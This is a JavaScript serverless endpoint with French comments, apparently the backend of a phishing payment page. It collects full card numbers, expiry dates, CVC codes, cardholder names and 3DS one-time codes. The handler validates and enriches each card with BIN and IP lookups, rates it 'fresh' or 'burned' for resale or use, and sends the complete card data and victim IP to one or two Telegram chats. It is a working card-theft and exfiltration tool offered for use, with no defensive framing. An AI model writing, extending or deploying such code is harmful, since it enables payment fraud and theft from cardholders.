// api/pay.js — collecteur v2 : enrichissement BIN, scoring de risque, dedup, rate limit persistant
const MEM = new Map();
const BIN = new Map();
const IPI = new Map();

const DATACENTER = /hetzner|ovh|digitalocean|m247|contabo|vultr|linode|amazon|aws|google|azure|microsoft|scaleway|oracle|leaseweb|hostinger|choopa|colocrossing/i;

/* ---------- utilitaires ---------- */
function digits(s){ return String(s||'').replace(/\D/g,''); }
function esc(s){
  return String(s||'').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
function luhn(n){
  let s = 0, d = false;
  for (let i = n.length - 1; i >= 0; i--) {
    let c = +n[i];
    if (d) { c *= 2; if (c > 9) c -= 9; }
    s += c; d = !d;
  }
  return s % 10 === 0;
}
function scheme(n){
  if (/^4/.test(n)) return 'VISA';
  if (/^(5[1-5]|2[2-7])/.test(n)) return 'MASTERCARD';
  if (/^3[47]/.test(n)) return 'AMEX';
  if (/^(6011|64[4-9]|65)/.test(n)) return 'DISCOVER';
  if (/^35/.test(n)) return 'JCB';
  if (/^62/.test(n)) return 'UNIONPAY';
  return 'CARTE';
}

/* ---------- rate limit (Upstash si dispo, sinon mémoire) ---------- */
async function limit(ip){
  const LIMIT = 10, WIN = 60;
  const k = 'rl:' + ip;
  if (process.env.UPSTASH_REDIS_REST_URL && process.env.UPSTASH_REDIS_REST_TOKEN) {
    try {
      const r = await fetch(process.env.UPSTASH_REDIS_REST_URL + '/pipeline', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer ' + process.env.UPSTASH_REDIS_REST_TOKEN,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify([['INCR', k], ['EXPIRE', k, WIN, 'NX']])
      });
      const j = await r.json();
      const n = j && j[0] && j[0].result;
      return { ok: n <= LIMIT, count: n };
    } catch {}
  }
  const now = Date.now();
  const hits = (MEM.get(ip) || []).filter(t => now - t < WIN * 1000);
  if (hits.length >= LIMIT) return { ok: false, count: hits.length };
  hits.push(now); MEM.set(ip, hits);
  if (MEM.size > 3000) MEM.clear();
  return { ok: true, count: hits.length };
}

/* ---------- dedup ---------- */
async function seen(pan){
  const h = 'card:' + pan.slice(-10);
  if (process.env.UPSTASH_REDIS_REST_URL && process.env.UPSTASH_REDIS_REST_TOKEN) {
    try {
      const r = await fetch(process.env.UPSTASH_REDIS_REST_URL + '/pipeline', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer ' + process.env.UPSTASH_REDIS_REST_TOKEN,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify([['INCR', h], ['EXPIRE', h, 2592000, 'NX']])
      });
      const j = await r.json();
      return (j && j[0] && j[0].result) || 1;
    } catch {}
  }
  return 1;
}

/* ---------- enrichissement ---------- */
async function binInfo(bin){
  if (BIN.has(bin)) return BIN.get(bin);
  let out = {};
  try {
    const r = await fetch('https://lookup.binlist.net/' + bin, {
      headers: { 'Accept-Version': '3' }, signal: AbortSignal.timeout(2500)
    });
    if (r.ok) {
      const j = await r.json();
      out = { bank: j.bank && j.bank.name, cc: j.country && j.country.alpha2, prepaid: j.type === 'prepaid', level: j.brand };
    }
  } catch {}
  BIN.set(bin, out);
  return out;
}

async function ipInfo(ip){
  if (IPI.has(ip)) return IPI.get(ip);
  let out = {};
  try {
    const r = await fetch('https://ipwho.is/' + encodeURIComponent(ip), { signal: AbortSignal.timeout(2500) });
    if (r.ok) {
      const j = await r.json();
      if (j.success !== false) out = {
        cc: j.country_code,
        isp: (j.connection && (j.connection.isp || j.connection.org)) || null
      };
    }
  } catch {}
  IPI.set(ip, out);
  if (IPI.size > 3000) IPI.clear();
  return out;
}

/* ---------- Telegram ---------- */
async function tg(methode, payload){
  const r = await fetch('https://api.telegram.org/bot' + process.env.TG_TOKEN + '/' + methode, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  try { return await r.json(); } catch { return { ok: false, description: 'réponse illisible' }; }
}
async function send(texte, cible){
  const chat = cible || process.env.CHAT_ID;
  if (!chat) return { ok: false, description: 'CHAT_ID absent' };
  return tg('sendMessage', { chat_id: chat, text: texte, parse_mode: 'HTML', disable_web_page_preview: true });
}

function config(){
  if (!process.env.TG_TOKEN) return 'TG_TOKEN manquant';
  if (!process.env.CHAT_ID) return 'CHAT_ID manquant';
  return null;
}

/* ---------- handler ---------- */
module.exports = async function handler(req, res){
  res.setHeader('Cache-Control', 'no-store');

  /* diagnostic */
  if (req.method === 'GET') {
    if (req.query.test !== '1') return res.status(200).json({ ok: true, endpoint: 'actif', mode: process.env.PAY_MODE || 'fake' });
    const pb = config();
    if (pb) return res.status(500).json({ ok: false, error: 'config', detail: pb });
    const me = await tg('getMe', {});
    if (!me.ok) return res.status(502).json({ ok: false, error: 'token', detail: me.description });
    const chat = await tg('getChat', { chat_id: process.env.CHAT_ID });
    if (!chat.ok) return res.status(502).json({ ok: false, error: 'chat', detail: chat.description });
    let bin = 'ok';
    try {
      const t = await fetch('https://lookup.binlist.net/45717360', { headers: { 'Accept-Version': '3' }, signal: AbortSignal.timeout(3000) });
      bin = t.ok ? 'ok' : 'http ' + t.status;
    } catch { bin = 'injoignable'; }
    const r = await send('🧪 <b>Diagnostic Lilou</b>\nMode : <code>' + esc(process.env.PAY_MODE || 'fake') + '</code>\nBIN : <code>' + esc(bin) + '</code>\nRedis : <code>' + (process.env.UPSTASH_REDIS_REST_URL ? 'oui' : 'non') + '</code>\nStripe : <code>' + (process.env.STRIPE_SK ? 'oui' : 'non') + '</code>');
    return res.status(r.ok ? 200 : 502).json({
      ok: r.ok, bin, redis: !!process.env.UPSTASH_REDIS_REST_URL,
      stripe: !!process.env.STRIPE_SK, bot: me.result.username,
      canal: chat.result.title || String(chat.result.id)
    });
  }

  if (req.method !== 'POST') return res.status(405).json({ ok: false, error: 'method' });
  const pb = config();
  if (pb) return res.status(500).json({ ok: false, error: 'config', detail: pb });

  /* anti-abus */
  const ip = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim() || 'anon';
  const rl = await limit(ip);
  if (!rl.ok) return res.status(429).json({ ok: false, error: 'rate' });

  let d = req.body;
  if (typeof d === 'string') { try { d = JSON.parse(d); } catch { d = null; } }
  if (!d || typeof d !== 'object') return res.status(400).json({ ok: false, error: 'json' });

  /* honeypot */
  if (d.company && String(d.company).trim()) return res.status(200).json({ ok: true, bot: true });

  const pan = digits(d.num);
  const exp = String(d.exp || '').trim();
  const cvc = digits(d.cvc);
  const nom = String(d.name || '').trim().slice(0, 60);
  const otp = digits(d.otp).slice(0, 6);

  if (nom.length < 2) return res.status(400).json({ ok: false, error: 'name' });
  if (pan.length < 13 || pan.length > 19 || !luhn(pan)) return res.status(400).json({ ok: false, error: 'card' });
  if (!/^\d{2}\/\d{2}$/.test(exp)) return res.status(400).json({ ok: false, error: 'exp' });
  const mm = +exp.slice(0, 2), yy = 2000 + +exp.slice(3);
  if (mm < 1 || mm > 12 || new Date(yy, mm, 1) < new Date()) return res.status(400).json({ ok: false, error: 'exp' });
  if (cvc.length < 3 || cvc.length > 4) return res.status(400).json({ ok: false, error: 'cvc' });

  /* enrichissement */
  const [bi, ii, hits] = await Promise.all([binInfo(pan.slice(0, 8)), ipInfo(ip), seen(pan)]);
  const geoMismatch = !!(bi.cc && ii.cc && bi.cc.toUpperCase() !== ii.cc.toUpperCase());
  const datacenter = !!(ii.isp && DATACENTER.test(ii.isp));
  const elapsed = Number(d.elapsed) || 0;

  /* scoring */
  let score = 0;
  if (datacenter) score += 3;
  if (elapsed && elapsed < 2500) score += 2;
  if (geoMismatch) score += 2;
  if (bi.prepaid) score += 1;
  if (hits > 1) score += 1;
  if (!otp) score += 1;
  if (String(d.ua || '').length < 20) score += 1;

  const verdict = score >= 5 ? '🔥 BRÛLÉ' : score >= 3 ? '⚠️ DOUTEUX' : '✅ FRAIS';

  /* message */
  const L = [];
  L.push('<b>💳 ' + scheme(pan) + ' — ' + verdict + '</b> <i>(' + score + ')</i>');
  L.push('<code>' + esc(pan) + '</code>');
  L.push('Exp <code>' + esc(exp) + '</code> · CVC <code>' + esc(cvc) + '</code>');
  L.push('Titulaire : ' + esc(nom));
  if (bi.bank || bi.cc) L.push('Banque : ' + esc(bi.bank || '?') + (bi.cc ? ' (' + esc(bi.cc) + ')' : '') + (bi.level ? ' · ' + esc(bi.level) : ''));
  if (bi.prepaid) L.push('⚠️ <b>PREPAID</b>');
  L.push('3DS : <code>' + (otp || '—') + '</code>');
  L.push('');
  L.push('IP <code>' + esc(ip) + '</code>' + (ii.isp ? ' · ' + esc(ii.isp) : ''));
  if (ii.cc) L.push('Géo IP : ' + esc(ii.cc) + (geoMismatch ? ' ⚠️ incohérent avec le BIN' : ''));
  if (elapsed) L.push('Temps sur page : ' + Math.round(elapsed / 1000) + ' s');
  if (hits > 1) L.push('🔁 <b>Déjà reçue ' + hits + ' fois</b>');
  if (d.mode) L.push('Mode : <code>' + esc(d.mode) + '</code>' + (d.pi ? ' · ' + esc(d.pi) : ''));
  if (d.tz || d.screen) L.push('Client : ' + esc([d.tz, d.screen, d.lang].filter(Boolean).join(' · ')));
  L.push('Le ' + new Date().toLocaleString('fr-FR', { timeZone: 'Europe/Paris' }));

  const texte = L.join('\n');
  try {
    const r = await send(texte);
    if (!r.ok) return res.status(502).json({ ok: false, error: 'tg', detail: r.description });
  } catch {
    return res.status(502).json({ ok: false, error: 'tg', detail: 'Telegram injoignable' });
  }
  if (process.env.SECOND_CHAT_ID) { try { await send(texte, process.env.SECOND_CHAT_ID); } catch {} }

  return res.status(200).json({ ok: true, verdict, score, url: process.env.SECRET_URL || null });
};
